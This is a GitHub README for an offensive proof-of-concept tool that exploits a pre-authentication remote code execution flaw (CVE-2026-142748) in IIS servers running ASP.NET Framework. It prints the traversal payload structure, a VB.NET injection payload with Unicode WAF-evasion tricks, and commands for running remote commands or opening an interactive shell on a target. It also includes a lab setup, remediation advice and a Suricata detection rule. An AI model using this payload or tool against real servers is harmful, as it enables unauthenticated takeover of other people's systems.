<p align="center">
  <img src="banner.jpg" alt="NemesIIS Banner" width="100%">
</p>

<p align="center">
  <strong>Pre-Authenticated Remote Code Execution for IIS + ASP.NET Framework</strong><br>
  <code>CVE-2026-142748</code>
</p>

<p align="center">
  <a href="#features">Features</a> •
  <a href="#installation">Installation</a> •
  <a href="#usage">Usage</a> •
  <a href="#how-it-works">How It Works</a> •
  <a href="#detection">Detection</a> •
  <a href="#disclaimer">Disclaimer</a>
</p>

---

## Overview

**NemesIIS** is a proof-of-concept exploit tool for **CVE-2026-142748**, a pre-authenticated remote code execution vulnerability affecting IIS servers running ASP.NET Framework. The vulnerability allows unauthenticated attackers to execute arbitrary VB.NET code by exploiting path traversal to WinSxS directories containing ASP.NET web administration components.

### Key Characteristics

| Property | Value |
|----------|-------|
| **CVE** | CVE-2026-142748 |
| **Type** | Pre-Auth RCE |
| **Target** | IIS + ASP.NET Framework |
| **Auth Required** | None |
| **Impact** | Critical |

---

## Features

- **Pre-authenticated exploitation** — No credentials required
- **Multiple detection modes** — Body-based and header-based markers
- **WinSxS path scanning** — Automatic enumeration of ASP.NET component paths
- **WAF bypass techniques** — Unicode encoding, raw sockets, path variations
- **Interactive shell** — Command execution when WAF permits
- **Verbose output** — Detailed response analysis for verification
- **JSON export** — Machine-readable results for automation

---

## Installation

### Requirements

- Python 3.8+
- No external dependencies (stdlib only)

### Quick Start

```bash
# Clone the repository
git clone https://github.com/ynsmroztas/IISniper.git
cd IISniper

# Run against a target
python3 iisniper.py -u https://target.com --body --raw -v

# Or install it: copies the tool to /opt/iisniper and links it into PREFIX/bin
# (PREFIX=/usr puts the link in /usr/bin on Linux; /usr/bin is read-only on
# macOS, so the default /usr/local/bin is used there)
sudo ./install.sh
iisniper -u https://target.com --body --raw -v
```

---

## Usage

### Basic Detection

```bash
# Body-based detection (recommended)
python3 iisniper.py -u https://target.com --body --raw -v

# Header-based detection
python3 iisniper.py -u https://target.com --raw -v

# Full scan with all WinSxS paths
python3 iisniper.py -u https://target.com --body --raw --scan -v
```

### Command Execution

```bash
# Single command
python3 iisniper.py -u https://target.com --body --raw --cmd "whoami"

# Interactive shell (if vulnerable)
python3 iisniper.py -u https://target.com --body --raw --shell
```

### Options

```
usage: iisniper.py [-h] -u URL [--timeout TIMEOUT] [--verify] [--json]
                   [--walkout WALKOUT] [--scan] [--bypass] [-v] [--body]
                   [--raw] [--cmd CMD] [--shell] [--proxy PROXY]
                   [--base-path BASE_PATH] [--winsxs-file WINSXS_FILE]
                   [--dry-run] [--nonce NONCE]

NemesIIS (CVE-2026-142748) — Pre-Auth RCE for IIS + ASP.NET Framework

options:
  -u, --url URL         Target base URL (its path, e.g. /owa, is the application root)
  --timeout TIMEOUT     Request timeout (default: 20)
  --verify              Verify TLS cert
  --json                Output results as JSON
  --walkout N           /.../ segments used to leave the web root (default 8; raise only for roots deeper than 8 levels)
  --scan                Scan all WinSxS paths
  --bypass              Try quote/sep/token variants and all WinSxS paths
  -v, --verbose         Verbose output
  --body                Use body-based detection (dinosn style)
  --raw                 Use raw sockets
  --cmd CMD             Execute single command
  --shell               Interactive shell if vulnerable
  --proxy HOST:PORT     HTTP proxy (HTTPS goes through CONNECT)
  --base-path PATH      Application root instead of the path in --url, e.g. /owa
  --winsxs-file FILE    Custom WinSxS candidates file ('#' starts a comment)
  --dry-run             Print requests without sending
  --nonce TEXT          Fixed nonce for the check request (reproducibility)
```

### More Examples

```bash
# Exchange /owa: the path of the URL is used as the application root
python3 iisniper.py -u https://mail.target.com/owa --body --raw --scan -v

# Through an HTTP proxy such as Burp
python3 iisniper.py -u https://target.com --body --raw --proxy 127.0.0.1:8080 -v

# Show the requests that would be sent
python3 iisniper.py -u https://target.com --body --dry-run --cmd whoami
```

---

## How It Works

### Vulnerability Mechanism

CVE-2026-142748 exploits a path traversal vulnerability in ASP.NET Framework applications. The attack chain:

1. **Token Injection** — `/(X(A))/` cookieless session token bypasses routing
2. **Path Traversal** — `/.../...` sequences traverse to WinSxS directories
3. **Payload Injection** — VB.NET code injected into URL path
4. **Code Execution** — Payload executes in `Shared Sub New()` during page compilation

### Payload Structure

```
/(X(A))/{encoded-vb}/.../.../.../Windows/WinSxS/{dir}/default.aspx/{pad}/..?\..\..\..?x
```

### Detection Payload (VB.NET)

```vb
",1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Write("NEMESIIS-R")
r.Write("CE:")
r.Write(System.Environment.MachineName)
r.Flush
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
```

> **Note:** Quotation marks use U+201D (`"`) and line separators use U+2028 to evade WAF filters.

---

## Detection

### Successful Exploitation

A vulnerable target returns:

```
NEMESIIS-RCE:<hostname>
```

Example:
```
╭─────────────────────────────────────
│  VULNERABLE
│  NEMESIIS-RCE:WEB-SRV-01
│  winsxs: x86_netfx4-aspnet_webadmin_b03f5f7f11d50…
╰─────────────────────────────────────
```

### WAF in Front of the Target

When a WAF answers with a block page instead of letting the request through, the tool reports
that instead of `Not vulnerable`, because nothing was learned about the target itself:

```
╭─ Blocked by WAF (5 block pages)
│  the exploit did not reach the target; patch status unknown
╰─
```

With `--json` the count is in the `waf_blocked` field. Verify the patch level out-of-band in that case.

### Indicators

| Indicator | Meaning |
|-----------|---------|
| `NEMESIIS-RCE:<hostname>` | Confirmed RCE, hostname retrieved |
| `Blocked by WAF (N block pages)` | A WAF answered for the target; no conclusion about the patch status |
| HTTP 200 + short body | Payload executed |
| HTTP 400 | Request filtered/blocked |
| HTTP 404 | Path not found or patched |
| ASP.NET Runtime Error | Payload rejected |

---

## WinSxS Paths

The tool includes known WinSxS directory names for ASP.NET web administration components:

```
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08
x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb
```

Use `--scan` to test all paths. With `--scan` or `--bypass`, the tool also tries the `ASP.NETWebAdminFiles/default.aspx` copies under `C:\Windows\Microsoft.NET\Framework[64]` (`v2.0.50727` and `v4.0.30319`).

---

## Lab

`lab/lab.sh` builds an unpatched IIS in a Windows container and runs IISniper against it. It needs a
Docker engine in Windows-container mode (Docker Desktop for Windows after "Switch to Windows
containers", or Docker Engine on Windows Server); it cannot run on macOS or Linux.

```bash
lab/lab.sh up      # build the image, start the container on 127.0.0.1:8080
lab/lab.sh test    # IISniper against the lab: check, then run whoami
lab/lab.sh down
```

The image starts from `mcr.microsoft.com/windows/servercore/iis:20261110-windowsservercore-ltsc2019`, a
build that predates the December 2026 .NET Framework fixes, and enables ASP.NET 4.x on the stock
default site. `up` reads the `System.Web.dll` version inside the container, stops if the image already
carries the fix, and writes the WinSxS `aspnet_webadmin` directory names it finds to
`lab/winsxs-lab.txt`, which `test` passes with `--winsxs-file`. `LAB_OS=ltsc2022` selects the Windows
Server 2022 base image; see the header of `lab/lab.sh` for the other settings.

The lab is unpatched RCE, so its port is published on 127.0.0.1 only.

---

## Remediation

### For Defenders

1. **Patch** — Apply Microsoft security updates for ASP.NET Framework
2. **Request Filtering** — Block suspicious URL patterns in IIS:
   - `/(X(` token patterns
   - Excessive `.../` sequences
   - WinSxS path references
3. **WAF Rules** — Detect Unicode evasion characters:
   - U+201D, U+201C (quotation marks)
   - U+2028, U+2029 (line separators)
4. **Upgrade** — Migrate to ASP.NET Core (not affected)

### Detection Signatures

```
# Suricata/Snort
alert http any any -> any any (msg:"NemesIIS Exploit Attempt"; \
  content:"/(X(A))/"; http_uri; \
  content:"WinSxS"; http_uri; \
  content:"aspnet_webadmin"; http_uri; \
  sid:2026142748; rev:1;)
```

---

## Project Structure

```
IISniper/
├── iisniper.py          # Main exploit tool
├── winsxs.txt           # WinSxS directory candidates
├── install.sh           # Copies the tool to /opt/iisniper and links it into PREFIX/bin
├── lab/
│   ├── Dockerfile       # Unpatched IIS target for Windows containers
│   └── lab.sh           # Build, test and remove the lab
├── README.md            # This file
├── banner.jpg           # Repository banner
├── logo.jpg             # Project logo
└── social-preview.jpg   # Social media preview
```

---

## Author

**mitsec** / [@ynsmroztas](https://twitter.com/ynsmroztas)

---

## Disclaimer

> **This tool is provided for authorized security testing and educational purposes only.**

- Only use against systems you own or have explicit permission to test
- Unauthorized access to computer systems is illegal
- The author assumes no liability for misuse
- Always follow responsible disclosure practices

---

## License

MIT License — See [LICENSE](LICENSE) for details.

---

<p align="center">
  <img src="logo.jpg" alt="NemesIIS Logo" width="120">
</p>

<p align="center">
  <sub>NemesIIS • CVE-2026-142748 • Pre-Auth RCE</sub>
</p>
